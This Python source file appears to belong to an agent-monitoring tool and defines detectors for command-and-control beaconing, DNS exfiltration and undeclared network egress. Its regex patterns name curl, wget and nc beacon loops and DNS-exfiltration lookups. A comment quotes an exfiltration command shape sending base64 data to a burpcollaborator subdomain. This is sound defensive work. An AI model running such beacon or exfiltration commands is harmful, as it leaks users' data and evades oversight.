def _session_rerouted(buffer: ActionBuffer, upto) -> bool:
    """An action in *buffer* up to and including *upto* (any action when
    None) rerouted loopback (_reroutes; read incrementally, first_in_session)."""
    first = first_in_session(buffer, "_aw_first_reroute2", _reroutes)
    if upto is None or first is upto:
        return first is not None
    return before_in_session(buffer, first, upto)


def _loopback_host(host: str) -> bool:
    from .local_defaults import loopback, split_port

    h = split_port(host.strip())
    return loopback(h) or h in ("0.0.0.0", "[::1]")


class C2CommunicationDetector(SecurityDetector):
    """Detects patterns consistent with command-and-control communication."""

    category = Category.NETWORK
    name = "c2_communication"
    description = "Potential C2 communication pattern detected"

    # C2 beacon patterns. Whole words only: "nc" inside "sync"/"function"
    # and "cron" inside "synchronous" flagged a KDE restart command (#41).
    # The word boundary before the program is spelled out as "a non-word
    # char before it" ([^\w\n] closing the .* gap), so RE2 can run it (no
    # \b mid-pattern); same lines match as with `.*\b`. Only whether a
    # command matches is used, never the span.
    BEACON_INDICATORS = [
        r"\bsleep\s+\d+\s*;(?:.*[^\w\n])?(?:curl|wget|nc)\b",  # Sleep + network
        r"\bwhile\s+true[^\w\n](?:.*[^\w\n])?(?:curl|wget)\b",  # Loop + network
        r"\bcron.*[^\w\n](?:curl|wget)\b",  # Scheduled network (cron, crontab)
    ]

    def __init__(self, window: int = 50):
        self.window = window
        # No RE2: split (agentwatch._regex), each optional `(?:.*[^\w\n])?`
        # written as two alternatives (beacon_split), so every alternative
        # runs exact at any length, one attempt per line the `.*` lands on.
        beacon = "|".join(self.BEACON_INDICATORS)
        self._pattern = compile_linear(
            beacon, re.IGNORECASE, bound=TINY_BOUND, split=True,
            fallback_form=beacon_split(self.BEACON_INDICATORS),
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        # Any session length (no warm-up: short CI and `claude -p` runs are
        # checked too); the window is the same.
        recent = buffer.last(self.window)

        # Check for beacon-like command patterns
        # The worst beacon in the window: a LAN poll (MEDIUM) never hides a
        # later one to another host (CRITICAL).
        beacon = None
        for action in recent:
            if not action.command or not self._pattern.search(action.command):
                continue
            kind = local_poll_kind(action.command)
            if kind is None:
                rest = _without_gh(action.command)
                if rest is not None and local_poll_kind(rest) is not None:
                    kind = "gh"
            if kind is not None and _session_rerouted(buffer, action):
                kind = None
            if kind == "loop":
                continue  # a local dev server: not a beacon
            severity = Severity.MEDIUM if kind in ("lan", "gh") else Severity.CRITICAL
            if beacon is None or severity.score_impact > beacon[0].score_impact:
                beacon = (severity, action, kind)
                if severity is Severity.CRITICAL:
                    break  # nothing is worse
        if beacon is not None:
            severity, action, kind = beacon
            details = {"command": redact_truncate(action.command, 80)}
            if severity is Severity.MEDIUM:
                details["lowered"] = "lan_poll" if kind == "lan" else "gh_beside_local_poll"
            return Warning(
                category=self.category,
                severity=severity,
                signal="c2_beacon",
                message={
                    "lan": "Repeated requests to a private-network address",
                    "gh": "Local poll with a GitHub CLI call beside it",
                }.get(kind, "Command pattern consistent with C2 beacon"),
                details=details,
            )

        # Check for regular network polling
        # Loopback (a local dev server, a debug port) is not a beacon, unless
        # the session set up a forward or a client config (_session_rerouted).
        network_actions = [a for a in recent if a.is_network]
        loop = [a for a in network_actions if a.network_host and _loopback_host(a.network_host)]
        if loop and not _session_rerouted(buffer, None):
            network_actions = [a for a in network_actions if not any(a is b for b in loop)]
        if len(network_actions) >= 5:
            # Check if hitting same host repeatedly
            hosts = [a.network_host for a in network_actions if a.network_host]
            host_counts = Counter(hosts)

            for host, count in host_counts.most_common(1):
                if count >= 4:
                    return Warning(
                        category=self.category,
                        severity=Severity.MEDIUM,
                        signal="repeated_beacon",
                        message=f"Repeated connections to {host} ({count}x)",
                        details={
                            "host": host,
                            "connection_count": count,
                        },
                    )

        return None


# Fallback window of the DNS exfiltration pattern (see its __init__).
DNS_BOUND = 256
# The dig alternative of DNS_EXFIL_PATTERNS and its no-RE2 fallback form.
DIG_ANY = r"dig\s+.*\."
DIG_ANY_SPLIT = r"dig[^\S\n].*\.|dig[^\S\n]*\n\s*(?=\S).*\."


class DNSExfiltrationDetector(SecurityDetector):
    """Detects potential DNS-based data exfiltration."""

    category = Category.EXFILTRATION
    name = "dns_exfiltration"
    description = "Potential DNS exfiltration detected"

    DNS_EXFIL_PATTERNS = [
        r"dig\s+.*\.",  # DNS queries
        r"nslookup\s+",
        r"host\s+\S+\.\S+\.",  # Subdomain queries
        r"curl.*\.burpcollaborator\.",
        r"curl.*\.oast\.",
        r"curl.*\.dnslog\.",
    ]

    def __init__(self):
        # `.*` between literals, quadratic per window on the `re` fallback (no
        # RE2): a 256-char window, about 3-5 s per MB of crafted input there.
        # 128 would meet 2 s/MB but miss realistic exfil commands
        # (curl https://$(... | base64).x.burpcollaborator.net).
        # split (no-RE2 fallback): `dig\s+.*\.` and the `curl.*` ones run as
        # one attempt per line; dig as two alternatives with the same matches
        # and spans (whitespace after dig on the line, or across a newline),
        # like takeover's socat (privilege.SOCAT_EXEC_SPLIT).
        dns = "|".join(self.DNS_EXFIL_PATTERNS)
        self._pattern = compile_linear(
            dns, re.IGNORECASE, bound=DNS_BOUND, split=True,
            fallback_form=dns.replace(DIG_ANY, DIG_ANY_SPLIT),
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        recent = buffer.last(15)

        for action in recent:
            if action.command and self._pattern.search(action.command):
                return Warning(
                    category=self.category,
                    severity=Severity.HIGH,
                    signal="dns_exfil",
                    message="Potential DNS exfiltration pattern",
                    details={"command": redact_truncate(action.command, 80)},
                )

        return None


# Claude Code telemetry and auto-update, observed live from claude.exe 2026-10-15; add, don't guess
KNOWN_AGENT_HOSTS = ("http-intake.logs.us5.datadoghq.com", "downloads.claude.ai")

# Non-blocking DNS cache shared by all detector instances: host -> (resolved_at, ips).
# ponytail: IP-level matching, so a CDN IP shared with an allowed host masks an
# undeclared one, and DoH/VPN/proxy traffic isn't seen; refreshed sets are unioned
# (never shrink) so CDN rotation can't cause false positives.
_DNS: dict[str, tuple[float, frozenset[str]]] = {}
_INFLIGHT: set[str] = set()
_DNS_LOCK = threading.Lock()
_DNS_TTL = 300.0


def _daemon(fn) -> None:
    threading.Thread(target=fn, name="egress-dns", daemon=True).start()


def _refresh(host: str, resolve) -> None:
    try:
        ips = frozenset(info[4][0] for info in resolve(host, 443))
    except Exception:  # any failure: empty set, else the host stays pending forever
        ips = frozenset()
    with _DNS_LOCK:
        old = _DNS.get(host)
        _DNS[host] = (time.monotonic(), ips | old[1] if old else ips)
        _INFLIGHT.discard(host)


def _lookup(host: str, resolve, spawn) -> frozenset[str] | None:
    """Cached IPs of *host*; None while its first resolution is pending. A miss
    or a stale entry (re-resolved while the old set is still served) is looked
    up via *spawn*, a background thread by default."""
    with _DNS_LOCK:
        hit = _DNS.get(host)
        start = host not in _INFLIGHT and (hit is None or time.monotonic() - hit[0] > _DNS_TTL)
        if start:
            _INFLIGHT.add(host)
    if start:
        spawn(lambda: _refresh(host, resolve))
    hit = _DNS.get(host)
    return hit[1] if hit else None


def _ip(text: str):
    try:
        return ipaddress.ip_address(text)
    except ValueError:
        return None


def _flaggable(ip: str) -> bool:
    a = _ip(ip)
    return a is not None and not (
        a.is_loopback or a.is_link_local or a.is_multicast or a.is_unspecified
    )


class UndeclaredEgressDetector(SecurityDetector):
    """Flags endpoints seen on the wire that no declared host explains.

    Allowed: LLM provider hosts, KNOWN_AGENT_HOSTS and every network_host in
    the buffer, by resolved IP. Loopback/link-local/multicast/unspecified are
    never flagged; private (RFC 1918) addresses are.

    Limits: connections shorter than the sampler's poll interval are missed;
    matching is IP-level; editor-hosted sessions are never sampled, so they
    never carry observed endpoints.
    """

    category = Category.NETWORK
    name = "undeclared_egress"
    description = "Network connection no action declared"

    def __init__(self, resolve=socket.getaddrinfo, spawn=_daemon):
        self._resolve = resolve
        self._spawn = spawn
        self.pending = False  # last check waited on DNS: re-run it next refresh

    def check(self, buffer: ActionBuffer) -> Warning | None:
        self.pending = False
        seen = [
            (ip, port) for a in buffer.last(20) for ip, port in a.observed_endpoints or ()
            if _flaggable(ip)
        ]
        if not seen:
            return None  # one-shot scans never sample: no DNS
        # Here, not at module level: ai_detect pulls in psutil and every agent
        # adapter, and the health registry (the hook) imports this module.
        from agentwatch.ai_detect import AI_PROVIDERS

        hosts = {h for domains in AI_PROVIDERS.values() for h in domains}
        hosts.update(KNOWN_AGENT_HOSTS)
        # Whole buffer: a keep-alive socket from an early WebFetch can outlive 20 actions.
        hosts.update(a.network_host for a in buffer.actions if a.network_host)
        allowed: set[str] = set()
        pending = False
        for host in hosts:
            if _ip(host) is not None:
                allowed.add(host)
                continue
            ips = _lookup(host, self._resolve, self._spawn)
            pending |= ips is None
            allowed |= ips or set()
        if pending:
            self.pending = True
            return None  # warm-up: the next tick decides
        undeclared = list(dict.fromkeys(  # most recent first
            f"[{ip}]:{port}" if ":" in ip else f"{ip}:{port}"
            for ip, port in reversed(seen) if ip not in allowed
        ))
        if not undeclared:
            return None
        more = f" (+{len(undeclared) - 1} more)" if len(undeclared) > 1 else ""
        return Warning(
            category=self.category,
            severity=Severity.MEDIUM,
            signal="undeclared_egress",
            message=f"Undeclared egress to {undeclared[0]}{more}",
            details={
                "endpoint": undeclared[0],
                "undeclared": undeclared[:5],
                "count": len(undeclared),
            },
        )
